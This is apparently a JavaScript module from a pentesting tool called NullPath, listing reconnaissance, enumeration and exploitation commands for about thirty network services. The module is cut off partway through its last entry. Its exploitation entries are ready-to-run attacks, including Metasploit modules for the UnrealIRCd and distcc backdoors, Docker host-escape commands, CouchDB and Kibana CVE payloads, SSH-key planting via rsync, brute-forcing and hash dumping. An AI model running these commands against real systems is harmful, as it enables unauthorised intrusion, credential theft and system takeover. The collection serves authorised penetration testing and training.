// ============================================================
// NullPath Command Library — Extended Network Services
// All missing ports/protocols from HackTricks network pentesting
// ============================================================

export const networkExtendedCommands = {
  'pop3': {
    reconnaissance: [
      { name: 'Nmap POP3', cmd: 'nmap -sV -sC -p 110,995 {{target}}', desc: 'POP3/POP3S detection', source: 'nmap-docs' },
      { name: 'Nmap POP3 scripts', cmd: 'nmap --script pop3-* -p 110 {{target}}', desc: 'All POP3 NSE scripts', source: 'nmap-docs' },
      { name: 'Banner grab', cmd: 'nc -vn {{target}} 110', desc: 'POP3 banner', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'POP3 login', cmd: 'telnet {{target}} 110\nUSER {{user}}\nPASS {{password}}', desc: 'Manual POP3 login', source: 'hacktricks' },
      { name: 'List messages', cmd: 'telnet {{target}} 110\nUSER {{user}}\nPASS {{password}}\nLIST\nRETR 1', desc: 'List and retrieve emails', source: 'hacktricks' },
      { name: 'Nmap POP3 NTLM', cmd: 'nmap --script pop3-ntlm-info -p 110 {{target}}', desc: 'Extract NTLM info from POP3', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Hydra POP3 brute', cmd: 'hydra -L users.txt -P passwords.txt {{target}} pop3 -t 4', desc: 'POP3 brute-force', source: 'hacktricks' },
    ],
  },

  'imap': {
    reconnaissance: [
      { name: 'Nmap IMAP', cmd: 'nmap -sV -sC -p 143,993 {{target}}', desc: 'IMAP/IMAPS detection', source: 'nmap-docs' },
      { name: 'Nmap IMAP scripts', cmd: 'nmap --script imap-* -p 143 {{target}}', desc: 'All IMAP NSE scripts', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'IMAP login', cmd: 'curl -k "imaps://{{target}}" --user {{user}}:{{password}}', desc: 'IMAP login via curl', source: 'hacktricks' },
      { name: 'List mailboxes', cmd: 'curl -k "imaps://{{target}}" --user {{user}}:{{password}} -X "LIST \"\" *"', desc: 'List IMAP folders', source: 'hacktricks' },
      { name: 'Read INBOX', cmd: 'curl -k "imaps://{{target}}/INBOX" --user {{user}}:{{password}}', desc: 'Read INBOX messages', source: 'hacktricks' },
      { name: 'Fetch message', cmd: 'curl -k "imaps://{{target}}/INBOX;UID=1" --user {{user}}:{{password}}', desc: 'Fetch specific email by UID', source: 'hacktricks' },
      { name: 'NTLM info', cmd: 'nmap --script imap-ntlm-info -p 143 {{target}}', desc: 'Extract NTLM info', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Hydra IMAP brute', cmd: 'hydra -L users.txt -P passwords.txt {{target}} imap -t 4', desc: 'IMAP brute-force', source: 'hacktricks' },
    ],
  },

  'ntp': {
    reconnaissance: [
      { name: 'Nmap NTP', cmd: 'nmap -sU -sV -p 123 {{target}}', desc: 'NTP service detection', source: 'nmap-docs' },
      { name: 'Nmap NTP scripts', cmd: 'nmap -sU --script ntp-* -p 123 {{target}}', desc: 'All NTP NSE scripts', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'ntpq peers', cmd: 'ntpq -p {{target}}', desc: 'Query NTP peers', source: 'hacktricks' },
      { name: 'NTP monlist', cmd: 'ntpdc -n -c monlist {{target}}', desc: 'NTP monlist — list recent clients (DDoS amplification check)', source: 'hacktricks' },
      { name: 'NTP readvar', cmd: 'ntpq -c readvar {{target}}', desc: 'Read NTP server variables', source: 'hacktricks' },
      { name: 'Nmap NTP monlist', cmd: 'nmap -sU --script ntp-monlist -p 123 {{target}}', desc: 'NTP monlist via Nmap', source: 'nmap-docs' },
    ],
  },

  'irc': {
    reconnaissance: [
      { name: 'Nmap IRC', cmd: 'nmap -sV -sC -p 194,6667,6660-7000 {{target}}', desc: 'IRC service detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'IRC connect', cmd: 'nc {{target}} 6667\nNICK testuser\nUSER testuser 0 * :Test\nLIST', desc: 'Manual IRC connection and channel listing', source: 'hacktricks' },
      { name: 'Nmap IRC info', cmd: 'nmap --script irc-info -p 6667 {{target}}', desc: 'IRC server information', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'UnrealIRCd backdoor', cmd: 'msfconsole -x "use exploit/unix/irc/unreal_ircd_3281_backdoor; set RHOSTS {{target}}; run"', desc: 'UnrealIRCd 3.2.8.1 backdoor', source: 'exploit-db', cve: 'CVE-2010-2075' },
    ],
  },

  'msrpc': {
    reconnaissance: [
      { name: 'Nmap MSRPC', cmd: 'nmap -sV -sC -p 135,593 {{target}}', desc: 'MSRPC service detection', source: 'nmap-docs' },
      { name: 'Nmap MSRPC scripts', cmd: 'nmap --script msrpc-enum -p 135 {{target}}', desc: 'MSRPC enumeration', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'rpcdump', cmd: 'impacket-rpcdump {{target}}', desc: 'Dump RPC endpoints', source: 'hacktricks' },
      { name: 'rpcclient', cmd: 'rpcclient -U "" -N {{target}}', desc: 'Connect via null session', source: 'hacktricks' },
      { name: 'rpcclient enumdomusers', cmd: 'rpcclient -U "" -N {{target}} -c "enumdomusers"', desc: 'Enumerate domain users via RPC', source: 'hacktricks' },
      { name: 'rpcclient querydispinfo', cmd: 'rpcclient -U "" -N {{target}} -c "querydispinfo"', desc: 'Get user display info', source: 'hacktricks' },
      { name: 'rpcclient enumprinters', cmd: 'rpcclient -U "" -N {{target}} -c "enumprinters"', desc: 'Enumerate printers', source: 'hacktricks' },
      { name: 'IOXIDResolver', cmd: 'python3 IOXIDResolver.py -t {{target}}', desc: 'Extract network interfaces via OXID resolver', source: 'hacktricks' },
    ],
  },

  'netbios': {
    reconnaissance: [
      { name: 'Nmap NetBIOS', cmd: 'nmap -sU -sV -p 137,138 {{target}}', desc: 'NetBIOS detection', source: 'nmap-docs' },
      { name: 'Nmap NetBIOS TCP', cmd: 'nmap -sV -p 139 {{target}}', desc: 'NetBIOS Session Service', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'nbtscan', cmd: 'nbtscan {{target}}/24', desc: 'NetBIOS name scan on subnet', source: 'hacktricks' },
      { name: 'nmblookup', cmd: 'nmblookup -A {{target}}', desc: 'NetBIOS name lookup', source: 'hacktricks' },
      { name: 'nbtstat', cmd: 'nbtstat -A {{target}}', desc: 'Windows NetBIOS status', source: 'hacktricks' },
    ],
  },

  'ipsec-ike': {
    reconnaissance: [
      { name: 'Nmap IKE', cmd: 'nmap -sU -p 500 {{target}}', desc: 'IKE/IPsec detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'ike-scan', cmd: 'ike-scan {{target}}', desc: 'IKE service discovery and fingerprinting', source: 'hacktricks' },
      { name: 'ike-scan aggressive', cmd: 'ike-scan -M -A {{target}}', desc: 'IKE aggressive mode — may reveal group name', source: 'hacktricks' },
      { name: 'ike-scan transform', cmd: 'ike-scan -M --trans=5,2,1,2 {{target}}', desc: 'Test specific IKE transforms', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'PSK crack', cmd: 'ike-scan -M -A --id={{group_name}} {{target}} | tee ike_output.txt\npsk-crack -d /usr/share/wordlists/rockyou.txt ike_output.txt', desc: 'Crack IKE pre-shared key from aggressive mode', source: 'hacktricks' },
    ],
  },

  'ipmi': {
    reconnaissance: [
      { name: 'Nmap IPMI', cmd: 'nmap -sU -p 623 {{target}}', desc: 'IPMI detection', source: 'nmap-docs' },
      { name: 'Nmap IPMI version', cmd: 'nmap -sU --script ipmi-version -p 623 {{target}}', desc: 'IPMI version detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'MSF IPMI version', cmd: 'msfconsole -x "use auxiliary/scanner/ipmi/ipmi_version; set RHOSTS {{target}}; run"', desc: 'IPMI version via Metasploit', source: 'hacktricks' },
      { name: 'ipmitool', cmd: 'ipmitool -I lanplus -H {{target}} -U {{user}} -P {{password}} user list', desc: 'List IPMI users', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'IPMI hash dump', cmd: 'msfconsole -x "use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS {{target}}; run"', desc: 'Dump IPMI password hashes (cipher zero vuln)', source: 'hacktricks' },
      { name: 'Crack IPMI hash', cmd: 'hashcat -m 7300 ipmi_hash.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack IPMI RAKP hash', source: 'hacktricks' },
      { name: 'Default creds', cmd: 'ipmitool -I lanplus -H {{target}} -U ADMIN -P ADMIN user list', desc: 'Test IPMI default credentials', source: 'hacktricks' },
    ],
  },

  'rsync': {
    reconnaissance: [
      { name: 'Nmap rsync', cmd: 'nmap -sV -p 873 {{target}}', desc: 'rsync service detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'List modules', cmd: 'rsync --list-only rsync://{{target}}/', desc: 'List rsync modules (shares)', source: 'hacktricks' },
      { name: 'List files', cmd: 'rsync --list-only rsync://{{target}}/{{module}}/', desc: 'List files in module', source: 'hacktricks' },
      { name: 'Download all', cmd: 'rsync -av rsync://{{target}}/{{module}}/ ./rsync_loot/', desc: 'Download entire module', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Upload SSH key', cmd: 'rsync -av ~/.ssh/authorized_keys rsync://{{target}}/{{module}}/root/.ssh/', desc: 'Plant SSH key via writable rsync module', source: 'hacktricks' },
    ],
  },

  'java-rmi': {
    reconnaissance: [
      { name: 'Nmap RMI', cmd: 'nmap -sV -p 1098,1099 {{target}}', desc: 'Java RMI detection', source: 'nmap-docs' },
      { name: 'Nmap RMI scripts', cmd: 'nmap --script rmi-* -p 1099 {{target}}', desc: 'All RMI NSE scripts', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'rmg enum', cmd: 'java -jar rmg.jar enum {{target}} {{port}}', desc: 'Remote Method Guesser enumeration', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'MSF RMI', cmd: 'msfconsole -x "use exploit/multi/misc/java_rmi_server; set RHOSTS {{target}}; set LHOST {{lhost}}; run"', desc: 'Java RMI server exploit', source: 'exploit-db' },
      { name: 'rmg serial', cmd: 'java -jar rmg.jar serial {{target}} {{port}} CommonsCollections6 "{{command}}"', desc: 'RMI deserialization attack', source: 'hacktricks' },
    ],
  },

  'oracle-tns': {
    reconnaissance: [
      { name: 'Nmap Oracle', cmd: 'nmap -sV -sC -p 1521 {{target}}', desc: 'Oracle TNS Listener detection', source: 'nmap-docs' },
      { name: 'Nmap Oracle scripts', cmd: 'nmap --script oracle-* -p 1521 {{target}}', desc: 'All Oracle NSE scripts', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'TNS version', cmd: 'tnscmd10g version -h {{target}}', desc: 'Oracle TNS version', source: 'hacktricks' },
      { name: 'TNS status', cmd: 'tnscmd10g status -h {{target}}', desc: 'Oracle TNS status', source: 'hacktricks' },
      { name: 'SID brute', cmd: 'odat sidbrute -s {{target}} -p 1521', desc: 'Brute-force Oracle SIDs', source: 'hacktricks' },
      { name: 'SID list', cmd: 'nmap --script oracle-sid-brute -p 1521 {{target}}', desc: 'Oracle SID brute via Nmap', source: 'nmap-docs' },
      { name: 'ODAT all', cmd: 'odat all -s {{target}} -p 1521 -d {{sid}}', desc: 'ODAT full enumeration', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Hydra Oracle brute', cmd: 'hydra -L users.txt -P passwords.txt {{target}} oracle-sid -s 1521', desc: 'Oracle brute-force', source: 'hacktricks' },
      { name: 'ODAT RCE', cmd: 'odat dbmsadvisor -s {{target}} -p 1521 -d {{sid}} -U {{user}} -P {{password}} --sysdba --exec "{{command}}"', desc: 'Oracle command execution', source: 'hacktricks' },
      { name: 'ODAT file upload', cmd: 'odat utlfile -s {{target}} -p 1521 -d {{sid}} -U {{user}} -P {{password}} --putFile /tmp shell.sh ./shell.sh', desc: 'Upload file to Oracle server', source: 'hacktricks' },
    ],
  },

  'docker': {
    reconnaissance: [
      { name: 'Nmap Docker', cmd: 'nmap -sV -p 2375,2376 {{target}}', desc: 'Docker API detection', source: 'nmap-docs' },
      { name: 'Docker API check', cmd: 'curl -s http://{{target}}:2375/version', desc: 'Check if Docker API is exposed', source: 'hacktricks' },
    ],
    enumeration: [
      { name: 'List containers', cmd: 'curl -s http://{{target}}:2375/containers/json', desc: 'List running containers', source: 'hacktricks' },
      { name: 'List all containers', cmd: 'curl -s http://{{target}}:2375/containers/json?all=1', desc: 'List all containers (including stopped)', source: 'hacktricks' },
      { name: 'List images', cmd: 'curl -s http://{{target}}:2375/images/json', desc: 'List Docker images', source: 'hacktricks' },
      { name: 'Docker info', cmd: 'curl -s http://{{target}}:2375/info', desc: 'Docker system info', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Docker RCE', cmd: 'curl -s -X POST http://{{target}}:2375/containers/create -H "Content-Type: application/json" -d \'{"Image":"alpine","Cmd":["/bin/sh"],"Binds":["/:/mnt"],"OpenStdin":true}\'', desc: 'Create container mounting host filesystem', source: 'hacktricks' },
      { name: 'Docker escape mount', cmd: 'docker run -v /:/mnt --rm -it alpine chroot /mnt sh', desc: 'Escape to host via volume mount', source: 'hacktricks' },
      { name: 'Docker escape privileged', cmd: 'docker run --privileged -it alpine sh\nmkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp', desc: 'Escape from privileged container', source: 'hacktricks' },
      { name: 'Docker sock escape', cmd: 'docker -H unix:///var/run/docker.sock run -v /:/mnt -it alpine chroot /mnt sh', desc: 'Escape via exposed docker.sock', source: 'hacktricks' },
      { name: 'deepce container enum', cmd: './deepce.sh', desc: 'Docker container escape enumeration', source: 'hacktricks' },
    ],
  },

  'docker-registry': {
    reconnaissance: [
      { name: 'Nmap Registry', cmd: 'nmap -sV -p 5000 {{target}}', desc: 'Docker Registry detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'List repos', cmd: 'curl -s http://{{target}}:5000/v2/_catalog', desc: 'List Docker repositories', source: 'hacktricks' },
      { name: 'List tags', cmd: 'curl -s http://{{target}}:5000/v2/{{repo}}/tags/list', desc: 'List image tags', source: 'hacktricks' },
      { name: 'Get manifest', cmd: 'curl -s http://{{target}}:5000/v2/{{repo}}/manifests/latest', desc: 'Get image manifest', source: 'hacktricks' },
      { name: 'Download layer', cmd: 'curl -s http://{{target}}:5000/v2/{{repo}}/blobs/{{digest}} -o layer.tar.gz', desc: 'Download image layer blob', source: 'hacktricks' },
    ],
  },

  'mqtt': {
    reconnaissance: [
      { name: 'Nmap MQTT', cmd: 'nmap -sV -p 1883,8883 {{target}}', desc: 'MQTT broker detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'MQTT subscribe all', cmd: 'mosquitto_sub -h {{target}} -t "#" -v', desc: 'Subscribe to all MQTT topics', source: 'hacktricks' },
      { name: 'MQTT subscribe sys', cmd: 'mosquitto_sub -h {{target}} -t "$SYS/#" -v', desc: 'Subscribe to system topics', source: 'hacktricks' },
      { name: 'MQTT publish', cmd: 'mosquitto_pub -h {{target}} -t "test" -m "hello"', desc: 'Publish test message', source: 'hacktricks' },
      { name: 'MQTT auth test', cmd: 'mosquitto_sub -h {{target}} -t "#" -u {{user}} -P {{password}} -v', desc: 'MQTT with credentials', source: 'hacktricks' },
    ],
  },

  'amqp-rabbitmq': {
    reconnaissance: [
      { name: 'Nmap AMQP', cmd: 'nmap -sV -p 5671,5672 {{target}}', desc: 'AMQP detection', source: 'nmap-docs' },
      { name: 'Nmap RabbitMQ', cmd: 'nmap -sV -p 15672 {{target}}', desc: 'RabbitMQ Management detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Default login', cmd: 'curl -u guest:guest http://{{target}}:15672/api/overview', desc: 'Test default RabbitMQ creds (guest:guest)', source: 'hacktricks' },
      { name: 'List users', cmd: 'curl -u {{user}}:{{password}} http://{{target}}:15672/api/users', desc: 'List RabbitMQ users', source: 'hacktricks' },
      { name: 'List queues', cmd: 'curl -u {{user}}:{{password}} http://{{target}}:15672/api/queues', desc: 'List message queues', source: 'hacktricks' },
      { name: 'List exchanges', cmd: 'curl -u {{user}}:{{password}} http://{{target}}:15672/api/exchanges', desc: 'List exchanges', source: 'hacktricks' },
      { name: 'Get messages', cmd: 'curl -u {{user}}:{{password}} -X POST http://{{target}}:15672/api/queues/%2f/{{queue}}/get -H "Content-Type: application/json" -d \'{"count":10,"ackmode":"ack_requeue_true","encoding":"auto"}\'', desc: 'Read messages from queue', source: 'hacktricks' },
    ],
  },

  'memcache': {
    reconnaissance: [
      { name: 'Nmap Memcache', cmd: 'nmap -sV -p 11211 {{target}}', desc: 'Memcached detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Stats', cmd: 'echo "stats" | nc {{target}} 11211', desc: 'Get Memcached stats', source: 'hacktricks' },
      { name: 'Stats items', cmd: 'echo "stats items" | nc {{target}} 11211', desc: 'List stored item slabs', source: 'hacktricks' },
      { name: 'Stats cachedump', cmd: 'echo "stats cachedump {{slab_id}} 100" | nc {{target}} 11211', desc: 'Dump keys from slab', source: 'hacktricks' },
      { name: 'Get key', cmd: 'echo "get {{key}}" | nc {{target}} 11211', desc: 'Retrieve a cached value', source: 'hacktricks' },
      { name: 'Stats slabs', cmd: 'echo "stats slabs" | nc {{target}} 11211', desc: 'Memory slab stats', source: 'hacktricks' },
      { name: 'memcdump', cmd: 'memcdump --servers={{target}}', desc: 'Dump all Memcached keys', source: 'hacktricks' },
      { name: 'memccat', cmd: 'memccat --servers={{target}} {{key}}', desc: 'Read specific key value', source: 'hacktricks' },
    ],
  },

  'couchdb': {
    reconnaissance: [
      { name: 'Nmap CouchDB', cmd: 'nmap -sV -p 5984,6984 {{target}}', desc: 'CouchDB detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Server info', cmd: 'curl http://{{target}}:5984/', desc: 'CouchDB version info', source: 'hacktricks' },
      { name: 'List databases', cmd: 'curl http://{{target}}:5984/_all_dbs', desc: 'List all databases', source: 'hacktricks' },
      { name: 'List docs', cmd: 'curl http://{{target}}:5984/{{db}}/_all_docs', desc: 'List all documents in database', source: 'hacktricks' },
      { name: 'Read doc', cmd: 'curl http://{{target}}:5984/{{db}}/{{doc_id}}', desc: 'Read specific document', source: 'hacktricks' },
      { name: 'Users', cmd: 'curl http://{{target}}:5984/_users/_all_docs', desc: 'List CouchDB users', source: 'hacktricks' },
      { name: 'Config', cmd: 'curl http://{{target}}:5984/_config', desc: 'Read CouchDB config (admin party check)', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Admin party', cmd: 'curl -X PUT http://{{target}}:5984/_config/admins/admin -d \'"password"\'', desc: 'Create admin in admin party mode', source: 'hacktricks' },
      { name: 'CVE-2017-12635', cmd: 'curl -X PUT http://{{target}}:5984/_users/org.couchdb.user:oops -H "Content-Type: application/json" -d \'{"type":"user","name":"oops","roles":["_admin"],"roles":[],"password":"password"}\'', desc: 'CouchDB privilege escalation', source: 'hacktricks', cve: 'CVE-2017-12635' },
    ],
  },

  'cassandra': {
    reconnaissance: [
      { name: 'Nmap Cassandra', cmd: 'nmap -sV -p 9042,9160 {{target}}', desc: 'Cassandra detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'cqlsh connect', cmd: 'cqlsh {{target}} 9042', desc: 'Connect to Cassandra', source: 'hacktricks' },
      { name: 'List keyspaces', cmd: 'cqlsh {{target}} -e "DESCRIBE KEYSPACES;"', desc: 'List all keyspaces', source: 'hacktricks' },
      { name: 'Describe tables', cmd: 'cqlsh {{target}} -e "USE {{keyspace}}; DESCRIBE TABLES;"', desc: 'List tables in keyspace', source: 'hacktricks' },
      { name: 'Dump table', cmd: 'cqlsh {{target}} -e "SELECT * FROM {{keyspace}}.{{table}} LIMIT 100;"', desc: 'Read table data', source: 'hacktricks' },
    ],
  },

  'hadoop': {
    reconnaissance: [
      { name: 'Nmap Hadoop', cmd: 'nmap -sV -p 50030,50060,50070,50075,50090,8088 {{target}}', desc: 'Hadoop service detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'NameNode info', cmd: 'curl http://{{target}}:50070/dfshealth.html', desc: 'Hadoop NameNode web UI', source: 'hacktricks' },
      { name: 'HDFS browse', cmd: 'curl http://{{target}}:50070/explorer.html', desc: 'Browse HDFS filesystem', source: 'hacktricks' },
      { name: 'YARN apps', cmd: 'curl http://{{target}}:8088/ws/v1/cluster/apps', desc: 'List YARN applications', source: 'hacktricks' },
      { name: 'List HDFS', cmd: 'curl "http://{{target}}:50070/webhdfs/v1/?op=LISTSTATUS"', desc: 'List HDFS root directory', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'YARN RCE', cmd: 'python3 yarn_rce.py -rh {{target}} -rp 8088 -lh {{lhost}} -lp {{lport}}', desc: 'YARN ResourceManager unauthenticated RCE', source: 'hacktricks' },
    ],
  },

  'splunk': {
    reconnaissance: [
      { name: 'Nmap Splunk', cmd: 'nmap -sV -p 8089,8000 {{target}}', desc: 'Splunk detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Splunk login', cmd: 'curl -k https://{{target}}:8089/services/auth/login -d "username=admin&password=changeme"', desc: 'Test default Splunk creds', source: 'hacktricks' },
      { name: 'Server info', cmd: 'curl -k https://{{target}}:8089/services/server/info', desc: 'Splunk server info', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Splunk RCE app', cmd: 'python3 PySplunkWhisperer2_remote.py --host={{target}} --port=8089 --username=admin --password={{password}} --payload="{{command}}"', desc: 'Splunk RCE via custom app deployment', source: 'hacktricks' },
    ],
  },

  'kibana': {
    reconnaissance: [
      { name: 'Nmap Kibana', cmd: 'nmap -sV -p 5601 {{target}}', desc: 'Kibana detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Kibana status', cmd: 'curl http://{{target}}:5601/api/status', desc: 'Kibana status and version', source: 'hacktricks' },
      { name: 'Kibana spaces', cmd: 'curl http://{{target}}:5601/api/spaces/space', desc: 'List Kibana spaces', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'CVE-2019-7609 RCE', cmd: '.es(*).props(label.__proto__.env.AAAA="require(\"child_process\").exec(\"{{command}}\")")\\n.props(label.__proto__.env.NODE_OPTIONS="--require /proc/self/environ")', desc: 'Kibana prototype pollution RCE', source: 'hacktricks', cve: 'CVE-2019-7609' },
    ],
  },

  'influxdb': {
    reconnaissance: [
      { name: 'Nmap InfluxDB', cmd: 'nmap -sV -p 8086 {{target}}', desc: 'InfluxDB detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Ping', cmd: 'curl http://{{target}}:8086/ping -v', desc: 'InfluxDB ping (version in headers)', source: 'hacktricks' },
      { name: 'Show databases', cmd: 'curl "http://{{target}}:8086/query?q=SHOW+DATABASES"', desc: 'List InfluxDB databases', source: 'hacktricks' },
      { name: 'Show measurements', cmd: 'curl "http://{{target}}:8086/query?db={{database}}&q=SHOW+MEASUREMENTS"', desc: 'List measurements in database', source: 'hacktricks' },
      { name: 'Show users', cmd: 'curl "http://{{target}}:8086/query?q=SHOW+USERS"', desc: 'List InfluxDB users', source: 'hacktricks' },
      { name: 'Read data', cmd: 'curl "http://{{target}}:8086/query?db={{database}}&q=SELECT+*+FROM+{{measurement}}+LIMIT+100"', desc: 'Query measurement data', source: 'hacktricks' },
    ],
  },

  'modbus': {
    reconnaissance: [
      { name: 'Nmap Modbus', cmd: 'nmap -sV -p 502 {{target}}', desc: 'Modbus detection', source: 'nmap-docs' },
      { name: 'Nmap Modbus discover', cmd: 'nmap --script modbus-discover -p 502 {{target}}', desc: 'Modbus device discovery', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Read coils', cmd: 'python3 -c "from pymodbus.client import ModbusTcpClient;c=ModbusTcpClient(\"{{target}}\");c.connect();print(c.read_coils(0,16))"', desc: 'Read Modbus coils', source: 'hacktricks' },
      { name: 'Read registers', cmd: 'python3 -c "from pymodbus.client import ModbusTcpClient;c=ModbusTcpClient(\"{{target}}\");c.connect();print(c.read_holding_registers(0,16))"', desc: 'Read Modbus holding registers', source: 'hacktricks' },
    ],
  },

  'x11': {
    reconnaissance: [
      { name: 'Nmap X11', cmd: 'nmap -sV -p 6000 {{target}}', desc: 'X11 detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'xdpyinfo', cmd: 'xdpyinfo -display {{target}}:0', desc: 'X11 display info — tests if open', source: 'hacktricks' },
      { name: 'Nmap X11 access', cmd: 'nmap --script x11-access -p 6000 {{target}}', desc: 'X11 access check', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'X11 screenshot', cmd: 'xwd -root -screen -silent -display {{target}}:0 > screenshot.xwd\nconvert screenshot.xwd screenshot.png', desc: 'Capture X11 screen', source: 'hacktricks' },
      { name: 'X11 keylogger', cmd: 'xspy {{target}}', desc: 'Capture X11 keystrokes', source: 'hacktricks' },
      { name: 'X11 shell', cmd: 'xterm -display {{target}}:0 &', desc: 'Open terminal on target X11 display', source: 'hacktricks' },
    ],
  },

  'winrm': {
    reconnaissance: [
      { name: 'Nmap WinRM', cmd: 'nmap -sV -p 5985,5986 {{target}}', desc: 'WinRM detection', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Evil-WinRM', cmd: 'evil-winrm -i {{target}} -u {{user}} -p {{password}}', desc: 'WinRM shell', source: 'hacktricks' },
      { name: 'Evil-WinRM PtH', cmd: 'evil-winrm -i {{target}} -u {{user}} -H {{hash}}', desc: 'WinRM pass-the-hash', source: 'hacktricks' },
      { name: 'Evil-WinRM key', cmd: 'evil-winrm -i {{target}} -c cert.pem -k key.pem -S', desc: 'WinRM with certificate', source: 'hacktricks' },
      { name: 'CrackMapExec WinRM', cmd: 'crackmapexec winrm {{target}} -u {{user}} -p {{password}}', desc: 'WinRM auth check', source: 'hacktricks' },
      { name: 'CrackMapExec exec', cmd: 'crackmapexec winrm {{target}} -u {{user}} -p {{password}} -x "whoami"', desc: 'Execute command via WinRM', source: 'hacktricks' },
    ],
  },

  'ajp': {
    reconnaissance: [
      { name: 'Nmap AJP', cmd: 'nmap -sV -p 8009 {{target}}', desc: 'Apache JServ Protocol detection', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Ghostcat LFI', cmd: 'python3 ajpShooter.py http://{{target}}:8080 8009 /WEB-INF/web.xml read', desc: 'Ghostcat AJP file read (CVE-2020-1938)', source: 'hacktricks', cve: 'CVE-2020-1938' },
      { name: 'Ghostcat Nmap', cmd: 'nmap --script ajp-brute,ajp-headers,ajp-methods,ajp-request -p 8009 {{target}}', desc: 'AJP enumeration via Nmap', source: 'nmap-docs' },
    ],
  },

  'squid-proxy': {
    reconnaissance: [
      { name: 'Nmap Squid', cmd: 'nmap -sV -p 3128 {{target}}', desc: 'Squid proxy detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Proxy scan internal', cmd: 'curl --proxy http://{{target}}:3128 http://127.0.0.1/', desc: 'Access internal services via Squid proxy', source: 'hacktricks' },
      { name: 'Internal port scan', cmd: 'for port in 80 443 8080 8443 3306 5432; do curl -s -o /dev/null -w "%{http_code} $port\\n" --proxy http://{{target}}:3128 http://127.0.0.1:$port/; done', desc: 'Port scan internal hosts via proxy', source: 'hacktricks' },
      { name: 'spose scan', cmd: 'python3 spose.py --proxy http://{{target}}:3128 --target 127.0.0.1', desc: 'Squid Pivoting Open Port Scanner', source: 'hacktricks' },
    ],
  },

  'iscsi': {
    reconnaissance: [
      { name: 'Nmap iSCSI', cmd: 'nmap -sV -p 3260 {{target}}', desc: 'iSCSI detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Discover targets', cmd: 'iscsiadm -m discovery -t sendtargets -p {{target}}', desc: 'Discover iSCSI targets', source: 'hacktricks' },
      { name: 'Login', cmd: 'iscsiadm -m node --targetname={{iqn}} -p {{target}} --login', desc: 'Login to iSCSI target', source: 'hacktricks' },
      { name: 'List sessions', cmd: 'iscsiadm -m session', desc: 'List active iSCSI sessions', source: 'hacktricks' },
    ],
  },

  'distcc': {
    reconnaissance: [
      { name: 'Nmap distcc', cmd: 'nmap -sV -p 3632 {{target}}', desc: 'distcc detection', source: 'nmap-docs' },
    ],
    exploitation: [
      { name: 'Nmap distcc exec', cmd: 'nmap --script distcc-cve2004-2687 -p 3632 {{target}}', desc: 'distcc command execution', source: 'nmap-docs', cve: 'CVE-2004-2687' },
      { name: 'MSF distcc', cmd: 'msfconsole -x "use exploit/unix/misc/distcc_exec; set RHOSTS {{target}}; set LHOST {{lhost}}; run"', desc: 'distcc RCE via Metasploit', source: 'exploit-db' },
    ],
  },

  'pptp': {
    reconnaissance: [
      { name: 'Nmap PPTP', cmd: 'nmap -sV -p 1723 {{target}}', desc: 'PPTP VPN detection', source: 'nmap-docs' },
      { name: 'Nmap PPTP hostname', cmd: 'nmap --script pptp-version -p 1723 {{target}}', desc: 'Extract PPTP hostname', source: 'nmap-docs' },
    ],
  },

  'tftp': {
    reconnaissance: [
      { name: 'Nmap TFTP', cmd: 'nmap -sU -p 69 {{target}}', desc: 'TFTP detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'TFTP get', cmd: 'tftp {{target}}\ntftp> get {{filename}}', desc: 'Download file via TFTP', source: 'hacktricks' },
      { name: 'TFTP put', cmd: 'tftp {{target}}\ntftp> put {{filename}}', desc: 'Upload file via TFTP', source: 'hacktricks' },
      { name: 'Nmap TFTP enum', cmd: 'nmap -sU --script tftp-enum -p 69 {{target}}', desc: 'Enumerate common TFTP files', source: 'nmap-docs' },
    ],
  },

  'finger': {
    reconnaissance: [
      { name: 'Nmap Finger', cmd: 'nmap -sV -p 79 {{target}}', desc: 'Finger service detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Finger user', cmd: 'finger {{user}}@{{target}}', desc: 'Query specific user', source: 'hacktricks' },
      { name: 'Finger all', cmd: 'finger @{{target}}', desc: 'List all logged-in users', source: 'hacktricks' },
